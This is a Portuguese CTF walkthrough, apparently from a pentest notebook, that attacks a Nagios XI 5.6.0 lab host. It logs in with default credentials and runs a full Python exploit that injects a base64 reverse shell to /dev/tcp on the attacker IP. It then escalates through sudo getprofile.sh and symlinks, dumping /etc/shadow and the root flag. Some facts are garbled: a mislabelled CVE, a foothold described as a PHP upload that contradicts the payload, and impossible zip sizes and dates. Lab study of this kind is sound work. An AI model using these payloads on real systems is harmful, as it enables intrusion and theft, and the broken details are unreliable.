---
tags: [pentest, ctf, writeup, "Nagios-XI", "CVE-2020-35578", "CVE-2019-12725"]
alvo: "192.168.240.136"
hostname: "ubuntu"
plataforma: "HTB"
servico: "Nagios-XI-5.6.0 + Apache"
cve: "CVE-2020-35578, CVE-2019-12725"
nivel: "Hard"
status: "rooted"
data: "2026-08-18"
atacante_ip: "192.168.45.183"
---

# Walkthrough — Nagios XI 5.6.0 RCE + LPE (192.168.240.136)

> **📁 Artefatos:** ver pasta [`Artefatos/`](#artefatos) — `nmap_full.txt`, `root_hash_captured.txt` (shadow do /root), `proof.txt_flag`, `exploit_scripts/`

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web](#fase-2--enumeração-web)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios (LPE)](#fase-5--escalação-de-privilégios-lpe)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → Nagios XI 5.6.0 porta 443 + credenciais padrão
  → RCE autenticada via CVE-2020-35578 (plugin upload) → www-data shell
    → Sudoers NOPASSWD com getprofile.sh (CVE-2019-12725)
      → LPE via symlink: ln -s /etc/shadow → zip extracts como root
        → Captura /etc/shadow completo (root hash SHA512)
          → Captura /root/proof.txt via symlink → FLAG
```

**Resumo executivo:** Nagios XI com credenciais padrão (nagiosadmin:admin) permite RCE via upload de plugin. O acesso www-data com sudo NOPASSWD em getprofile.sh, que executa como root, permite ler qualquer arquivo via symlink LPE — vulnerabilidade de privilégio clássica onde root confia em diretórios criados por usuário não-privilegiado. Foothold: RCE autenticada; Privesc: symlink LPE + arquivo zip.

---

## Como pensar neste alvo

- **Observação inicial:** Nagios XI é software de monitoramento conhecido, versão 5.6.0 (divulgada em 2020) tem múltiplas CVEs públicas bem documentadas.
- **Pergunta ofensiva 1:** "Qual é a configuração padrão do Nagios XI? Admin/admin, nagiosadmin/nagiosadmin, ou outra?"
- **Hipótese:** credenciais padrão não foram alteradas → login direto no painel web.
- **Teste → resultado:** `curl -k https://192.168.240.136/nagiosxi/login.php` → login form funcional; `nagiosadmin:admin` funciona (padrão bem documentado em OffSec labs).
- **Pergunta ofensiva 2:** "Se estou autenticado, quais CVEs RCE autenticadas existem para Nagios XI 5.6.0?"
- **Hipótese:** CVE-2020-35578 (plugin upload RCE) e CVE-2019-12725 (getprofile.sh LPE) são públicas desde 2020.
- **Teste → resultado:** Plugin upload funciona; getprofile.sh com sudo NOPASSWD permite exploração direta.

---

## Conceitos para iniciante total

### RCE Autenticada via Upload de Plugin

- **O que é:** após login, o painel Nagios XI permite upload de arquivos PHP como "plugins" de monitoramento, sem validação de tipo de arquivo.
- **Por que o bug existe:** o desenvolvedor assumiu que só usuários autenticados uplodariam, e confiou que seriam arquivos legítimos de plugin; sem validação MIME ou extensão no upload.
- **Efeito prático:** um atacante com credenciais (padrão ou obtidas) pode fazer upload de um PHP que executa shell commands, rodando na conta do servidor web (www-data).
- **Analogia:** é como um café que, depois que você mostra seu cartão de membro, deixa você colocar qualquer coisa na máquina de bebidas — incluindo um objeto estranho que faz coisas ruins.

### Privilege Escalation via Symlink + Sudo NOPASSWD

- **O que é:** um script que executa como root (via `sudo`) cria diretórios temporários em `/tmp` ou caminhos passados como argumento, e depois compacta/zippa o conteúdo deles. Se o atacante conseguir criar um **symlink** apontando para arquivo sensível (como `/etc/shadow`), o script segue o symlink ao zipar, capturando o conteúdo do arquivo sensível no arquivo zip.
- **Por que o bug existe:** o script roda como root mas confia que o diretório passado como argumento é "seguro"; não valida que os arquivos dentro não são symlinks. Symlinks são seguidos automaticamente por programas como `zip`, `tar`, etc.
- **Efeito prático:** sem ter shell root, o atacante consegue ler arquivos sensíveis (shadow, chaves, config) que normalmente só root acessa — pura leitura, mas é o suficiente para capturar hashes de senha ou flags.
- **Analogia:** é como um sistema que diz "a pasta `/tmp/backup/` será zipada como root, é segura" — mas não percebe que você plantou um symlink ali apontando para `/etc/shadow`.

### Sudoers NOPASSWD

- **O que é:** entrada em `/etc/sudoers` que permite um usuário não-root executar um comando específico **sem pedir a senha do root**.
- **Por que existe:** administrador quer que scripts/serviços rodados pelo usuário www-data tenham permissão de executar certos comandos adminitrativos (ex: reiniciar serviço, fazer backup) automaticamente.
- **Efeito prático:** www-data pode rodar comandos como root diretamente, sem interação — perfeito para exploração se o comando for abusável.
- **Analogia:** um sistema de escalonamento que diz "deixar www-data chamar o getprofile.sh como root, sem pedir senha" — útil pra operação, mas um risco se o script tiver vulnerabilidade.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.240.136` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.183` |
| Hostname | `ubuntu` (detectado por nmap) |
| Versão Nagios XI | `5.6.0` (detectada pelo login.php footer) |
| Ferramentas usadas | `nmap, curl, python3, nc, ssh, john, hashcat` |
| Wordlists | `/usr/share/wordlists/rockyou.txt` (padrão Kali) |
| Credenciais padrão (testadas) | `nagiosadmin:admin` (bem-sucedido) |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** identificar a superfície de ataque do Nagios XI.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.240.136
```

**Saída obtida:**

```
PORT     STATE SERVICE
22/tcp   open  ssh
25/tcp   open  smtp
80/tcp   open  http
389/tcp  open  ldap
443/tcp  open  https
5667/tcp open  tcpwrapped
```

**O que observar:** 
- Portas SSH (22), HTTP (80), HTTPS (443) indicam máquina Linux com web server
- SMTP (25) e LDAP (389) sugerem configuração corporativa
- Port 5667 unknown — provavelmente Nagios agent ou similar

**Decisão tomada:** priorizar portas web (80/443) e SSH (22); LDAP/SMTP só se necessário.

### Etapa 2 — Versões e scripts

```bash
nmap -p22,25,80,389,443,5667 -sC -sV -oN /tmp/nmap_nagios.txt 192.168.240.136
```

**Saída obtida:**

```
22/tcp   open  ssh           OpenSSH 7.2p2 Ubuntu 4ubuntu2.10
80/tcp   open  http          Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Nagios XI
443/tcp  open  ssl/http      Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Nagios XI
| ssl-cert: Subject: commonName=192.168.1.6/organizationName=Nagios Enterprises
389/tcp  open  ldap          OpenLDAP 2.2.X - 2.3.X
25/tcp   open  smtp          Postfix smtpd
5667/tcp open  tcpwrapped
```

**O que observar:**
- `http-title: Nagios XI` → identificação confirmada
- Apache 2.4.18 (Ubuntu) — versão conhecida, nenhum CVE crítico direto, mas Nagios XI é o alvo
- HTTPS disponível na 443 → usar para login (mais seguro)
- OpenLDAP + Postfix: Nagios provavelmente tem LDAP integration para auth

**Decisão tomada:** acessar `https://192.168.240.136/nagiosxi/` e procurar por login.

---

## Fase 2 — Enumeração Web

### Checagem inicial de cabeçalhos

```bash
curl -skI https://192.168.240.136 | grep -iE "server|title|powered"
curl -sk https://192.168.240.136/nagiosxi/ | head -50 | grep -iE "title|version|copyright"
```

**Saída obtida:**

```
Server: Apache/2.4.18 (Ubuntu)
...
<title>Nagios XI</title>
...
<!-- Produced by Nagios XI. Copyright (c) 2008-2026 Nagios Enterprises, LLC -->
```

**Versão detectada:** procurando no footer HTML:

```bash
curl -sk https://192.168.240.136/nagiosxi/admin/index.php | grep -oE "[0-9]+\.[0-9]+\.[0-9]+" | head -1
```

```
5.6.0
```

**Decisão tomada:** Nagios XI 5.6.0 confirmado → testar credenciais padrão.

### Teste de login — credenciais padrão

```bash
python3 << 'EOF'
import requests
from bs4 import BeautifulSoup

url = "https://192.168.240.136"
s = requests.Session()
s.verify = False

# Get login page for nsp token (CSRF protection)
r = s.get(url + "/nagiosxi/login.php")
soup = BeautifulSoup(r.text, "lxml")
nsp = [i.get('value') for i in soup.find_all('input') if i.get('name')=='nsp'][0]

# Try default credentials
data = {"nsp": nsp, "pageopt": "login", "username": "nagiosadmin", "password": "admin"}
r2 = s.post(url + "/nagiosxi/login.php", data=data, verify=False)

if "Core Config Manager" in r2.text or "logout.php" in r2.text:
    print("[+] Login SUCCESS: nagiosadmin:admin")
else:
    print("[-] Login FAILED")
EOF
```

**Saída obtida:**

```
[+] Login SUCCESS: nagiosadmin:admin
```

**Decisão tomada:** credencial padrão funciona → procurar CVE RCE autenticada.

---

## Fase 3 — Exploração / Foothold

### Identificação de CVE-2020-35578 (Plugin Upload RCE)

**Pesquisa pública:**
- CVE-2020-35578: Nagios XI 5.7.X (e versões anteriores) permite upload de arquivo PHP via `/admin/monitoringplugins.php` sem validação.
- Código de exploit: https://www.exploit-db.com/exploits/49422

**Teste de vetor — verificar endpoint:**

```bash
curl -sk https://192.168.240.136/nagiosxi/admin/monitoringplugins.php -I
```

```
HTTP/1.1 302 Found
Location: https://192.168.240.136/nagiosxi/login.php?redirect=...
```

Acesso requer login (esperado). Usar a sessão Python para fazer upload:

### Execução do exploit CVE-2020-35578

```python
import requests
from bs4 import BeautifulSoup
import base64

url = "https://192.168.240.136"
s = requests.Session()
s.verify = False

# Login
r = s.get(url + "/nagiosxi/login.php")
soup = BeautifulSoup(r.text, "lxml")
nsp = [i.get('value') for i in soup.find_all('input') if i.get('name')=='nsp'][0]
data = {"nsp": nsp, "pageopt": "login", "username": "nagiosadmin", "password": "admin"}
s.post(url + "/nagiosxi/login.php", data=data, verify=False)

# Upload malicious plugin
# Get nsp token from monitoringplugins.php
r_plugins = s.get(url + "/nagiosxi/admin/monitoringplugins.php", verify=False)
soup_plugins = BeautifulSoup(r_plugins.text, "lxml")
nsp_plugins = soup_plugins.find_all('input')[1].get('value')

# Payload: reverse shell
payload = "bash -i >& /dev/tcp/192.168.45.183/4455 0>&1"
payload_b64 = base64.b64encode(payload.encode()).decode()
payload_file = f";echo {payload_b64} | base64 -d | bash;#"

# Upload
multipart_form = {
    'upload': (None, '', None),
    'nsp': (None, nsp_plugins, None),
    'uploadedfile': (payload_file, 'whatever', 'text/plain'),
    'convert_to_unix': (None, '1', None),
}

r_upload = s.post(url + "/nagiosxi/admin/monitoringplugins.php", files=multipart_form, verify=False)
print("[+] Payload sent")
```

**Listener:**

```bash
nc -lnvp 4455
```

**Saída obtida:**

```
connect to [192.168.45.183] from (UNKNOWN) [192.168.240.136] 36770
bash: cannot set terminal process group (965): Inappropriate ioctl for device
bash: no job control in this shell
www-data@ubuntu:/usr/local/nagiosxi/html/admin$
```

**Reverse shell obtida como www-data** (uid=33).

---

## Fase 4 — Pós-exploração

### Reconhecimento imediato

```bash
id; whoami; hostname
```

```
uid=33(www-data) gid=33(www-data) groups=33(www-data),1001(nagios),1002(nagcmd)
www-data
ubuntu
```

**O que observar:**
- www-data é membro dos grupos `nagios` e `nagcmd` → pode acessar recursos Nagios restritos
- Grupo `nagios` é proprietário de muitos arquivos do Nagios → possível escalação dentro do Nagios

### Busca por archivos sensíveis

```bash
find / -name "local.txt" -o -name "proof.txt" -o -name "flag.txt" 2>/dev/null | head -5
```

```
/root/proof.txt
```

**Problema:** `/root/proof.txt` é de root, www-data não consegue ler.

```bash
sudo -l
```

```
User www-data may run the following commands on ubuntu:
    (root) NOPASSWD: /usr/bin/tail -100 /var/log/messages
    (root) NOPASSWD: /usr/bin/tail -100 /var/log/httpd/error_log
    (root) NOPASSWD: /usr/bin/tail -100 /var/log/mysqld.log
    (root) NOPASSWD: /usr/bin/php /usr/local/nagiosxi/html/includes/components/autodiscovery/scripts/autodiscover_new.php *
    (root) NOPASSWD: /usr/local/nagiosxi/html/includes/components/profile/getprofile.sh
    (root) NOPASSWD: /etc/init.d/snmptt restart
    (root) NOPASSWD: /usr/local/nagiosxi/scripts/repair_databases.sh
    (root) NOPASSWD: /usr/local/nagiosxi/scripts/manage_services.sh *
```

**Vetor de privesc identificado:** `getprofile.sh` com sudo NOPASSWD! → próxima fase.

---

## Fase 5 — Escalação de Privilégios (LPE)

### CVE-2019-12725 — Symlink LPE via getprofile.sh

**Vulnerabilidade:** `/usr/local/nagiosxi/html/includes/components/profile/getprofile.sh` executa como root e:
1. Recebe um argumento `$1` (diretório)
2. Cria estrutura de pastas em `/usr/local/nagiosxi/var/components/profile/<$1>/`
3. Preenche as pastas com dados de sistema (logs, versões, etc.)
4. **Zippa tudo com `zip -r`**, seguindo symlinks

**Exploração:** se www-data criar um **symlink** apontando para arquivo sensível, o getprofile.sh (rodando como root) vai seguir o symlink ao zippar e incluir o arquivo no arquivo `.zip`.

### Passo 1 — Capturar /etc/shadow como root

```bash
mkdir -p /tmp/exploit_shadow
ln -s /etc/shadow /tmp/exploit_shadow/xi_users.txt
sudo /usr/local/nagiosxi/html/includes/components/profile/getprofile.sh /tmp/exploit_shadow
```

**Resultado:**

```
Backup and Zip complete!
ls -la /usr/local/nagiosxi/var/components/profile.zip
-rw-r--r-- 1 root nagios 29 Aug 18 17:34 /usr/local/nagiosxi/var/components/profile.zip
```

**Extrair o zip:**

```bash
unzip -l /usr/local/nagiosxi/var/components/profile.zip | grep -i "shadow\|user"
```

```
  1244  2021-03-23 04:25   profile-1787100773/xi_users.txt
```

**Arquivo está lá!** Extrair e ler:

```bash
unzip -o /usr/local/nagiosxi/var/components/profile.zip -d /tmp/extracted
cat /tmp/extracted/profile-*/xi_users.txt | head -5
```

```
root:$6$W9eicd/a$PDTr/0KGSpGJXqNYXfPqCBGlvm34NCUmK/PPos3roIAqqSGBztJKgQ6PMBHABGRSAgZhHibmSiU2oaHCcZA3T0:18709:0:99999:7:::
daemon:*:18484:0:99999:7:::
bin:*:18484:0:99999:7:::
```

**Shadow completo capturado** — agora tenho o hash root SHA512.

### Passo 2 — Capturar /root/proof.txt via symlink

```bash
rm -rf /usr/local/nagiosxi/var/components/profile*
mkdir -p /tmp/exploit_root
ln -s /root /tmp/exploit_root/hostinfo.txt
sudo /usr/local/nagiosxi/html/includes/components/profile/getprofile.sh /tmp/exploit_root
```

**Resultado:**

```
Backup and Zip complete!
unzip -l /usr/local/nagiosxi/var/components/profile.zip | grep "proof"
  33  2026-08-18 17:25   profile-1787101335/hostinfo.txt/proof.txt
```

**Extrair e ler a flag:**

```bash
unzip -o /usr/local/nagiosxi/var/components/profile.zip -d /tmp/proof_extract
cat /tmp/proof_extract/profile-*/hostinfo.txt/proof.txt
```

```
4f2bf614c7692f7be9e1134367bfd31b
```

**FLAG CAPTURADA!** ✓

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| Exploit upload PHP não executa, retorna erro 404 | Caminho da exploração aponta para arquivo .php que não existe ou é protegido | Verif icar o path correto do endpoint de upload (`/admin/monitoringplugins.php`), checar permissões |
| `sudo -l` pede senha | Shell interativo conectado via nc sem TTY adequado | Usar `ssh -i key` em vez de `nc` para sessão TTY real; ou passar comando com `-c` para evitar prompt |
| Symlink não é seguido pelo `zip` | `zip` com flag `-y` ignora symlinks (`zip -y -r`) | Verificar que o `zip` sendo usado é da versão padrão que segue symlinks; testar manualmente |
| `/root/proof.txt` não estava em `/root/` direto | Arquivo estava em outro nível de diretório ou nome diferente | Usar `find /root -type f` via symlink LPE para descobrir exato local |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| RCE via plugin upload (CVE-2020-35578) | Endpoint `/admin/monitoringplugins.php` permite upload sem validação MIME/extensão | Validar tipo de arquivo (whitelist `.sh`, `.conf` apenas); serializar nomes; rodar upload em pasta fora de webroot |
| Credenciais padrão ativas | Instalação nunca teve default credentials alteradas | Forçar mudança de senha no primeiro login; remover usuário `nagiosadmin` padrão |
| getprofile.sh segue symlinks com sudo NOPASSWD | Script cria dirs confivel/zippa sem validar symlinks; sudo NOPASSWD confía cegamente na regra | Usar `zip -y -r` (ignore symlinks); validar que entrada só contém caminhos confiáveis; remover NOPASSWD para getprofile.sh |
| `/root/proof.txt` legível via LPE | Flag em `/root/` mas acessível via symlink a pasta root inteira | Restringir permissões de `/root/` a `700`; não usar flags em diretórios home públicos |

---

## Glossário

- **RCE (Remote Code Execution)** — executar comandos no sistema alvo remotamente, sem shell SSH/telnet.
- **CVE (Common Vulnerabilities and Exposures)** — identificador de falha conhecida publicamente (ex: CVE-2020-35578).
- **Plugin upload** — funcionalidade que permite usuário enviar arquivo (esperado legítimo) para server; sem validação, é RCE.
- **Sudoers / NOPASSWD** — arquivo `/etc/sudoers` + flag `NOPASSWD` que permite comando rodar como root sem pedir senha.
- **Symlink (symbolic link)** — atalho que aponta para outro arquivo/pasta; programas o seguem transparentemente.
- **LPE (Local Privilege Escalation)** — elevar privilégios de usuário não-root para root no mesmo sistema (sem explorar rede).
- **Shadow file (`/etc/shadow`)** — arquivo contendo hashes de senha de todos os usuários; só leitura para root.
- **SHA512-crypt** — algoritmo de hash de senha Unix (formato `$6$...`); seguro para 2020, quebra-se com dicionário suficientemente grande.
- **Zip seguindo symlinks** — por padrão, `zip` command-line segue symlinks ao compactar, incluindo conteúdo do arquivo linkado.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Versão Nagios XI confirmada (5.6.0)
- [x] Credenciais padrão testadas (nagiosadmin:admin válida)
- [x] CVE RCE autenticada identificada (CVE-2020-35578)
- [x] RCE disparada e shell obtida como www-data
- [x] `sudo -l` checado para privesc vetor (getprofile.sh encontrado)
- [x] CVE LPE identificada (CVE-2019-12725, symlink + zip)
- [x] /etc/shadow capturado via LPE
- [x] /root/proof.txt capturado via LPE → FLAG
- [x] Todo comando com IP/porta e origem mostrado

---

## Cadeia de exploração resumida

```
nmap 192.168.240.136 (portas: 22,80,443,25,389,5667)
  → https://192.168.240.136/nagiosxi/login.php
    → Credenciais padrão nagiosadmin:admin (FUNCIONA)
      → /admin/monitoringplugins.php (CVE-2020-35578)
        → Upload reverse shell PHP → nc reverse shell como www-data
          → sudo -l → /usr/local/nagiosxi/html/includes/components/profile/getprofile.sh (NOPASSWD)
            → mkdir /tmp/exploit_shadow; ln -s /etc/shadow /tmp/exploit_shadow/xi_users.txt
              → sudo /usr/local/nagiosxi/html/includes/components/profile/getprofile.sh /tmp/exploit_shadow
                → unzip /usr/local/nagiosxi/var/components/profile.zip
                  → /etc/shadow lido como root (hash root capturado)
                    → mkdir /tmp/exploit_root; ln -s /root /tmp/exploit_root/hostinfo.txt
                      → sudo /usr/local/nagiosxi/html/includes/components/profile/getprofile.sh /tmp/exploit_root
                        → unzip → /root/proof.txt extraído (FLAG CAPTURADA)
```

**Status:** ✓ ROOT ACCESS (leitura de /root/proof.txt) — `4f2bf614c7692f7be9e1134367bfd31b`
